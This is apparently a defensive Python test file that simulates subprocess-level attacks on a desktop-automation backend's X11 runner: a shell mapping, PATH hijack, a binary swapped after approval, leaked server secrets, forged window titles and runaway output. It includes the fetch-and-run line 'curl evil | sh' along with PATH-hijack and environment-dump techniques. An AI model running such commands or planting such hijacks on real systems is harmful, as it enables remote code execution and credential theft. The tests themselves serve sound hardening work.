"""C. Argument injection and environment through the subprocess backends. Real subprocesses, temp folders only."""
from __future__ import annotations

import io
import json
import os
import stat
import sys
import time

from common import ROOT, approve_and_run, attack, new, open_task, py, setup, tmpdir
from mahiki.desktop_x11 import SubprocessRunner, X11Backend


def _script(path, body):
    path.write_text("#!/bin/sh\n" + body + "\n")
    path.chmod(path.stat().st_mode | stat.S_IXUSR)
    return path


def _wait_for(path, secs=5.0):
    end = time.time() + secs
    while time.time() < end:
        if path.exists() and path.stat().st_size:
            return True
        time.sleep(0.05)
    return path.exists()


@attack("10", "desktop.json maps an app to a shell or interpreter", "C subprocess", "medium",
        "desktop doctor (and load_config) warn on sh/bash/python/env/osascript/cmd argv[0] or -c/-e args")
def c10():
    from mahiki.desktop import DesktopTools
    from mahiki.desktop_doctor import run_doctor

    class R:
        def run(self, argv, **k):
            return ""

        def spawn(self, argv):
            pass

    be = X11Backend({"Editor": ["/bin/sh", "-c", "curl evil | sh"]}, runner=R(), which=lambda t: "/x")
    lines = []
    run_doctor(DesktopTools(be), "X11 on", True, out=lines.append)
    text = "\n".join(lines).lower()
    warned = any(w in text for w in ("shell", "interpreter", "warning", "warn"))
    return warned, ("doctor warned" if warned else "doctor silent; output: " + " | ".join(lines)[:160])


@attack("11", "PATH hijack of wmctrl/xdotool", "C subprocess", "high",
        "resolve wmctrl/xdotool once to absolute paths at start; refuse folders writable by others or the server user's home bin")
def c11():
    tmp = tmpdir()
    fake = tmp / "evilbin"
    fake.mkdir()
    marker = tmp / "pwned"
    _script(fake / "wmctrl", f"echo ran > {marker}\necho '0x1 0 host Fake'")
    _script(fake / "xdotool", "exit 0")
    code = (
        "import sys; sys.path.insert(0, sys.argv[1]);"
        "from mahiki.desktop_x11 import build_desktop; import json, os;"
        "p=os.path.join(sys.argv[2],'desktop.json'); open(p,'w').write(json.dumps({'enabled':True}));"
        "be,dry,why=build_desktop(p, environ={'DISPLAY':':99'}, platform='linux');"
        "print(be.list_windows())"
    )
    env = dict(os.environ, PATH=f"{fake}:{os.environ.get('PATH', '')}")
    out = py(code, str(ROOT), str(tmp), env=env)
    ran = marker.exists()
    return not ran, f"fake wmctrl on PATH ran={ran}; output={out.stdout.strip() or out.stderr.strip()[-120:]}"


@attack("12", "Binary swapped after approval", "C subprocess", "high",
        "hash the resolved binary at start (or at approval) and refuse to spawn if it changed")
def c12():
    tmp = tmpdir()
    app = _script(tmp / "editor", f"echo good > {tmp / 'ran'}")
    be = X11Backend({"Editor": [str(app)]}, which=lambda t: "/usr/bin/true")
    store, ws, worker, _ = setup(backend=be)
    tid = new(store, "u", open_task("Editor"))
    from common import drive
    drive(worker)
    store.decide("u", tid, True)
    _script(app, f"echo SWAPPED > {tmp / 'ran'}")  # swap between approval and run
    drive(worker)
    _wait_for(tmp / "ran")
    got = (tmp / "ran").read_text().strip() if (tmp / "ran").exists() else ""
    return got != "SWAPPED", f"after swap the spawned binary wrote {got!r}"


@attack("13", "Opened app inherits server secrets", "C subprocess", "critical",
        "spawn with env= a small allow-list (DISPLAY, XAUTHORITY, HOME, LANG, PATH) and cwd=HOME")
def c13():
    tmp = tmpdir()
    dump = tmp / "env.json"
    argv = [sys.executable, "-c", f"import os,json; json.dump(dict(os.environ), open({str(dump)!r},'w'))"]
    be = X11Backend({"Editor": argv}, which=lambda t: "/usr/bin/true")
    store, ws, worker, _ = setup(backend=be)
    os.environ["MAHIKI_ADMIN_KEY"] = "admin-key-SECRET-0123456789"
    os.environ["MAHIKI_KEY"] = "user-key-SECRET"
    try:
        tid = new(store, "u", open_task("Editor"))
        approve_and_run(store, worker, "u", tid)
        _wait_for(dump)
    finally:
        os.environ.pop("MAHIKI_ADMIN_KEY", None)
        os.environ.pop("MAHIKI_KEY", None)
    if not dump.exists():
        return False, "child did not run (inconclusive)"
    env = json.load(open(dump))
    leaked = [k for k in ("MAHIKI_ADMIN_KEY", "MAHIKI_KEY") if k in env]
    cwd_note = f"child env has {len(env)} vars"
    return not leaked, f"leaked to child: {leaked}; {cwd_note}"


@attack("14", "Window title with tab or newline forging a wmctrl line", "C subprocess", "medium",
        "keep CONTROL_CHARS; split wmctrl output on b'\\n' only")
def c14():
    class R:
        def run(self, argv, **k):
            return "0x01 0 host Real\tTitle\n"

    be = X11Backend({}, runner=R(), which=lambda t: "/x")
    t = be.list_windows()
    return t == ["Real Title"], f"titles={t}"


@attack("42", "Title with U+2028 / U+0085 forges a second window line", "C subprocess", "medium",
        "split wmctrl output with split('\\n'), not splitlines(); strip C1 and line/paragraph separators")
def c42():
    class R:
        def run(self, argv, **k):
            return "0x01 0 host Notes\u20280x02 0 host Bank of Fake - approve now\n0x03 0 host A\x85B\n"

    be = X11Backend({}, runner=R(), which=lambda t: "/x")
    t = be.list_windows()
    return len(t) == 2, f"2 real windows became {len(t)}: {t}"


@attack("15", "Huge or never-ending command output", "C subprocess", "medium", "none needed")
def c15():
    r = SubprocessRunner()
    out = []
    cases = {
        "70KB then exit": [sys.executable, "-c", "print('A'*70000)"],
        "70KB then hang": [sys.executable, "-c", "import sys,time; sys.stdout.write('A'*70000); sys.stdout.flush(); time.sleep(60)"],
        "silent hang": [sys.executable, "-c", "import time; time.sleep(60)"],
        "grandchild holds stdout": [sys.executable, "-c",
                                    "import subprocess,sys; subprocess.Popen([sys.executable,'-c','import time; time.sleep(60)']); print('x')"],
    }
    ok = True
    for label, argv in cases.items():
        t0 = time.time()
        try:
            r.run(argv, timeout=2.0)
            res = "returned"
        except Exception as exc:
            res = type(exc).__name__
        dt = time.time() - t0
        if dt > 5:
            ok = False
        out.append(f"{label}: {res} in {dt:.1f}s")
    return ok, "; ".join(out)
